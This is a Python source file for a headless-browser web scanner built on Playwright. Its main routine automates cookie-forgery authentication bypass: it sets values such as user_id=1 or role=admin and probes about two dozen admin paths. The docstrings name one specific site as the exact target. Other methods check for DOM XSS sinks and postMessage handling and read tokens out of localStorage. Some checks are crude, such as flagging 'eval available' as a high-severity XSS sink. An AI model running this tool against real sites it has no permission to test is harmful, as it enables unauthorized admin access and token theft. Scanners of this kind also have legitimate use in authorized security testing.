import re
import time
import json
import os
from typing import Dict, List, Any
from urllib.parse import urlparse, urljoin


class BrowserEngine:
    """Headless Browser Engine — tests websites like a real browser.
    
    Why this matters:
    - Python requests: sends raw HTTP (no JS execution, no cookie context)
    - Headless browser: executes JS, handles cookies like a real user
    
    This catches bugs like:
    - Cookie-based auth bypass (set cookie via JS, access admin)
    - DOM XSS (requires JS execution)
    - Client-side auth logic flaws
    - OAuth flows
    - WebSocket connections
    - Single Page Application (SPA) vulnerabilities
    """

    def __init__(self, headless=True):
        self.headless = headless
        self.browser = None
        self.page = None
        self.available = False
        self._try_import()

    def _try_import(self):
        """Try to import Playwright."""
        try:
            import playwright
            self.available = True
        except ImportError:
            self.available = False

    def start(self):
        """Start headless browser."""
        if not self.available:
            print("  [BROWSER] Playwright not installed. Run: pip install playwright && playwright install chromium")
            return False
        
        try:
            from playwright.sync_api import sync_playwright
            self._pw = sync_playwright().start()
            self.browser = self._pw.chromium.launch(headless=self.headless)
            self.page = self.browser.new_page()
            self.page.set_default_timeout(15000)
            print("  [BROWSER] Headless browser started")
            return True
        except Exception as e:
            print(f"  [BROWSER] Failed to start: {e}")
            return False

    def stop(self):
        """Stop headless browser."""
        try:
            if self.page:
                self.page.close()
            if self.browser:
                self.browser.close()
            if hasattr(self, '_pw'):
                self._pw.stop()
        except:
            pass

    def navigate(self, url: str) -> Dict:
        """Navigate to URL and get page info."""
        try:
            self.page.goto(url, wait_until='domcontentloaded')
            return {
                'url': self.page.url,
                'title': self.page.title(),
                'status': 200,
                'body': self.page.content(),
                'cookies': self.page.context.cookies(),
            }
        except Exception as e:
            return {'url': url, 'error': str(e)}

    def set_cookie_and_access(self, url: str, cookies: Dict[str, str], path: str) -> Dict:
        """Set cookies via JS and access a path.
        
        This is the EXACT attack vector for ditznesia.com:
        1. Navigate to site
        2. Set cookie via document.cookie
        3. Navigate to admin path
        4. Check if admin content loads
        """
        try:
            # Navigate to base URL first
            parsed = urlparse(url)
            base = f"{parsed.scheme}://{parsed.netloc}"
            self.page.goto(base, wait_until='domcontentloaded')
            
            # Set cookies via JavaScript (like a real attacker)
            for name, value in cookies.items():
                self.page.evaluate(f'document.cookie = "{name}={value}; path=/"')
            
            # Navigate to target path
            target = urljoin(base, path)
            self.page.goto(target, wait_until='domcontentloaded')
            
            body = self.page.content()
            current_url = self.page.url
            title = self.page.title()
            
            # Check if we got admin content (not login page)
            is_login = self._is_login_page(body)
            has_admin = self._has_admin_content(body)
            
            return {
                'url': current_url,
                'title': title,
                'body_len': len(body),
                'is_login': is_login,
                'has_admin': has_admin,
                'cookies_set': cookies,
                'path': path,
                'success': has_admin and not is_login,
            }
        except Exception as e:
            return {'url': url, 'error': str(e), 'success': False}

    def test_cookie_auth_bypass(self, url: str) -> List[Dict]:
        """Test cookie-based auth bypass using real browser.
        
        This is the EXACT technique for ditznesia.com:
        document.cookie = "user_id=1; path=/" -> access /admin/dashboard
        """
        findings = []
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"
        
        # Cookie patterns from real bugs
        cookie_patterns = [
            {'name': 'user_id_1', 'cookies': {'user_id': '1'}},
            {'name': 'user_id_admin', 'cookies': {'user_id': 'admin'}},
            {'name': 'role_admin', 'cookies': {'role': 'admin'}},
            {'name': 'admin_true', 'cookies': {'admin': 'true'}},
            {'name': 'is_admin_1', 'cookies': {'is_admin': '1'}},
            {'name': 'authenticated', 'cookies': {'authenticated': 'true'}},
            {'name': 'logged_in', 'cookies': {'logged_in': '1'}},
            {'name': 'auth_true', 'cookies': {'auth': 'true'}},
            {'name': 'access_granted', 'cookies': {'access_granted': 'true'}},
            {'name': 'session_admin', 'cookies': {'session': 'admin'}},
            {'name': 'ditznesia_style', 'cookies': {'user_id': '1', 'expires_at': '9999999999'}},
            {'name': 'multi_cookie', 'cookies': {'user_id': '1', 'role': 'admin', 'authenticated': 'true'}},
        ]
        
        # Admin paths
        admin_paths = [
            '/admin', '/admin/', '/admin/dashboard', '/admin/login',
            '/dashboard', '/panel', '/manage', '/control',
            '/wp-admin', '/administrator', '/user/admin',
            '/api/admin', '/api/v1/admin', '/member/admin',
            '/staff', '/backend', '/backoffice', '/internal',
            '/settings', '/config', '/console', '/debug',
        ]
        
        print(f"  [BROWSER] Testing {len(admin_paths)} paths x {len(cookie_patterns)} cookie patterns...")
        
        # Get baseline (no cookies)
        baseline_results = {}
        for path in admin_paths:
            try:
                target = urljoin(base, path)
                self.page.goto(target, wait_until='domcontentloaded', timeout=8000)
                body = self.page.content()
                baseline_results[path] = {
                    'is_login': self._is_login_page(body),
                    'body_len': len(body),
                    'title': self.page.title(),
                }
            except:
                baseline_results[path] = {'is_login': False, 'body_len': 0, 'title': ''}
            time.sleep(0.2)
        
        # Test each cookie combo
        for pattern in cookie_patterns:
            for path in admin_paths:
                result = self.set_cookie_and_access(url, pattern['cookies'], path)
                
                if result.get('error'):
                    continue
                
                baseline = baseline_results.get(path, {'is_login': False, 'body_len': 0})
                
                # Check if cookie bypassed auth
                if result.get('success'):
                    findings.append({
                        'type': 'cookie_auth_bypass',
                        'severity': 'CRITICAL',
                        'detail': f'{pattern["name"]} bypasses {path}',
                        'confidence': 0.95,
                        'url': result['url'],
                        'cookies': pattern['cookies'],
                        'title': result.get('title', ''),
                    })
                    print(f"    [CRITICAL] {pattern['name']} -> {path} = ADMIN ACCESS!")
                
                # Check if content changed significantly
                elif not result.get('is_login') and baseline.get('is_login'):
                    findings.append({
                        'type': 'cookie_content_change',
                        'severity': 'HIGH',
                        'detail': f'{pattern["name"]} bypasses login at {path}',
                        'confidence': 0.8,
                        'url': result['url'],
                        'cookies': pattern['cookies'],
                    })
                    print(f"    [HIGH] {pattern['name']} bypasses login at {path}")
                
                time.sleep(0.1)
        
        return findings

    def test_dom_xss(self, url: str) -> List[Dict]:
        """Test DOM-based XSS using real browser."""
        findings = []
        
        try:
            self.page.goto(url, wait_until='domcontentloaded')
            
            # Check for DOM XSS sinks
            sinks = self.page.evaluate('''() => {
                const sinks = [];
                // Check for innerHTML usage
                if (document.querySelector('[innerHTML]')) sinks.push('innerHTML attribute');
                // Check for document.write
                if (document.write.toString().includes('[native code]')) sinks.push('document.write available');
                // Check for eval
                if (typeof eval === 'function') sinks.push('eval available');
                return sinks;
            }''')
            
            for sink in sinks:
                findings.append({
                    'type': 'dom_xss_sink',
                    'severity': 'HIGH',
                    'detail': f'DOM XSS sink: {sink}',
                    'confidence': 0.7,
                })
        except:
            pass
        
        return findings

    def test_javascript_events(self, url: str) -> List[Dict]:
        """Test JavaScript event handling for vulnerabilities."""
        findings = []
        
        try:
            self.page.goto(url, wait_until='domcontentloaded')
            body = self.page.content()
            
            # Check for postMessage without origin check
            if 'postMessage' in body and 'origin' not in body.lower():
                findings.append({
                    'type': 'postmessage_no_origin',
                    'severity': 'HIGH',
                    'detail': 'postMessage without origin validation — cross-origin data theft',
                    'confidence': 0.7,
                })
            
            # Check for WebSocket without origin check
            if 'WebSocket' in body or 'wss://' in body:
                findings.append({
                    'type': 'websocket_detected',
                    'severity': 'MEDIUM',
                    'detail': 'WebSocket detected — test for CSWSH',
                    'confidence': 0.6,
                })
            
            # Check for sensitive data in localStorage/sessionStorage
            try:
                local_data = self.page.evaluate('() => { let d={}; for(let i=0;i<localStorage.length;i++){let k=localStorage.key(i); d[k]=localStorage.getItem(k);} return d; }')
                if local_data:
                    for key, val in local_data.items():
                        if any(s in key.lower() for s in ['token', 'auth', 'session', 'user', 'admin']):
                            findings.append({
                                'type': 'sensitive localStorage',
                                'severity': 'HIGH',
                                'detail': f'Sensitive data in localStorage: {key}={str(val)[:50]}',
                                'confidence': 0.8,
                            })
            except:
                pass
            
        except:
            pass
        
        return findings

    def _is_login_page(self, body: str) -> bool:
        """Check if page is a login page."""
        indicators = ['login', 'sign in', 'password', 'username', 'email', 'masuk', 'daftar', 'enter credentials']
        body_lower = body.lower()
        return sum(1 for i in indicators if i in body_lower) >= 2

    def _has_admin_content(self, body: str) -> bool:
        """Check if page contains admin content."""
        indicators = ['admin', 'dashboard', 'manage', 'settings', 'users list', 'user management',
                      'system', 'configuration', 'logs', 'monitoring']
        body_lower = body.lower()
        return sum(1 for i in indicators if i in body_lower) >= 2

    def get_stats(self) -> Dict:
        return {
            'available': self.available,
            'browser_running': self.browser is not None,
        }
